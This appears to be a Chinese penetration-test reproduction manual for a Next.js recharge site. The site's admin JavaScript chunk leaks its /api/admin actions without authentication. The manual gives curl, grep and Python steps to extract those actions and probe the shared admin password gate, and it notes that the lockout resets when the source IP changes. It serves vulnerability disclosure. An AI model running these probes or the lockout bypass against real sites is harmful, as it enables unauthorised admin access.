# 自研 Next.js 代充站后台 SPA chunk 零鉴权泄露 /api/admin 全量调用契约（复现手册）

## 0. 前置条件
- 目标公网可达；**零账号 / 零 Cookie / 零 Token**。
- 全程 `curl --noproxy '*'` 直连（走平台 mitm 代理会间歇 TLS 断连、改写响应 → 假阴性），桌面 Chrome UA。
- 授权约束：口令类只做弱凭据验证（≤50 次/入口、≤5 分钟），禁止字典与 DoS。

## 1. 定位后台 chunk
```bash
H=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" "$H/admin" -o admin.html
grep -oE '/_next/static/chunks/app/admin/[A-Za-z0-9._~/-]+\.js' admin.html | sort -u
curl -sS -k --noproxy '*' -A "$UA" "$H/_next/static/chunks/app/admin/page-<hash>.js" -o admin.js
```
判据：chunk 返回 **HTTP 200 + content-type: application/javascript + 数十 KB（实测 66,072 B）**，零认证。
若 `/admin` 不返回页面，可从首页或用构建清单 `/_next/static/<buildId>/_buildManifest.js` 枚举 chunk；hash 随构建轮换，**不要抄旧值**。

## 2. 静态提取 action 与 body 契约
```bash
grep -oE 'action:"[a-z_]+"' admin.js | sort -u
# 实测 9 条：
# get_data get_dashboard save_plan_costs import_cards delete_card
# update_order_status export_orders save_coupon delete_coupon

python3 - <<'PY'
import re
s = open('admin.js', encoding='utf-8', errors='ignore').read()
for m in re.finditer(r'action:"([a-z_]+)"', s):
    print('ACTION', m.group(1))
for m in re.finditer(r'fetch\("/api/admin[^"]*"', s):
    print('FETCH', m.group(0))
for kw in ('import_cards','export_orders','save_plan_costs','update_order_status','issue-cdk'):
    i = s.find(kw)
    if i >= 0:
        print('\n--', kw, '--\n', s[max(0, i-400):i+600])
PY
```
实测字段语义：

| action | body 关键字段 | 作用 |
|---|---|---|
| get_data / get_dashboard | action, password | 后台数据/看板 |
| save_plan_costs | costs{} | 写各套餐成本价 |
| import_cards | planId, cardCodes（多行）, 覆盖标志 | 批量导入兑换凭证 |
| delete_card | cardId | 删除凭证 |
| update_order_status | orderId, status, cardCode | 改订单状态；自定义交付直接喂兑换凭证 |
| export_orders | filters{userId,account,orderId,ip,product,status,startAt,endAt,sort} | 导出 xlsx 订单 |
| save_coupon | code, amount, planId, expiresAt, isActive | 增改优惠码 |
| delete_coupon | code | 删优惠码 |

另有未在导航出现的 `/api/admin/issue-cdk`：`{plan, count, paymentCountry, paymentCurrency, password, requestId}`。

## 3. 确认接口真实存在与唯一闸门
```bash
curl -sS -k --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -d '{"action":"get_data","password":"wrongpass"}' "$H/api/admin" -w '\n[%{http_code}]\n'
```
判据：**401 + `{"success":false,"message":"管理密码不正确"}`**；同源连续 8 次失败 → **429 + `retry-after: 600`**，body「后台验证失败次数过多，请 10 分钟后再试」。
401/429 二值可判定、无用户名维度 ⇒ 唯一闸门是**单一共享管理口令**。该口令接口按源 IP 计数、换出口即重置的特性见 kb#27782（仅作判据说明，实际执行仍须遵守弱凭据验证预算）。

## 4. issue-cdk 可达性（重要边界）
`POST /api/admin/issue-cdk` 实测返回 **503（nginx 前置）**；其中一次请求在后端处理约 13.5s 后超时，另一次基线为固定 503 / 608B（未进应用层）。
结论：**只能确认契约已从 chunk 泄露，不能确认可匿名发码**，不要把它当作可直接利用的发码面。后续复验时先看 503 是否伴随后端处理时延，以区分 nginx 拦截 vs 应用超时。

## 5. 影响
把后台暴露面从「盲打口令」压缩为「一个口令换全功能」：泄露的 9 个 action 覆盖数据读取、成本价写入、兑换凭证批量导入、订单导出（含 userId/ip/account 过滤器）、自定义交付直接写入兑换凭证、优惠码增删，外加发码接口契约。验证者无需任何凭据即获得完整调用契约，口令一旦弱/泄露即全功能失守。

## 6. 失败常见原因
1. 抄旧 chunk hash → 404；必须从 /admin HTML 或 buildManifest 现取。
2. 走 mitm 代理 → TLS 断连/响应改写；改用 `--noproxy '*'`。
3. /admin 404 → 从首页 HTML 的 chunk 列表中 grep `admin`，或试 /manage /panel /dashboard。
4. 用 curl 默认 UA 被前置分流 → 换桌面 Chrome UA。
5. 把 `/api/admin/issue-cdk` 的 503 当作「接口可用」→ nginx 503 不代表进应用层（见第 4 节）。
6. 把 401 当作「无此接口」→ 401 恰恰证明接口存在且口令门生效。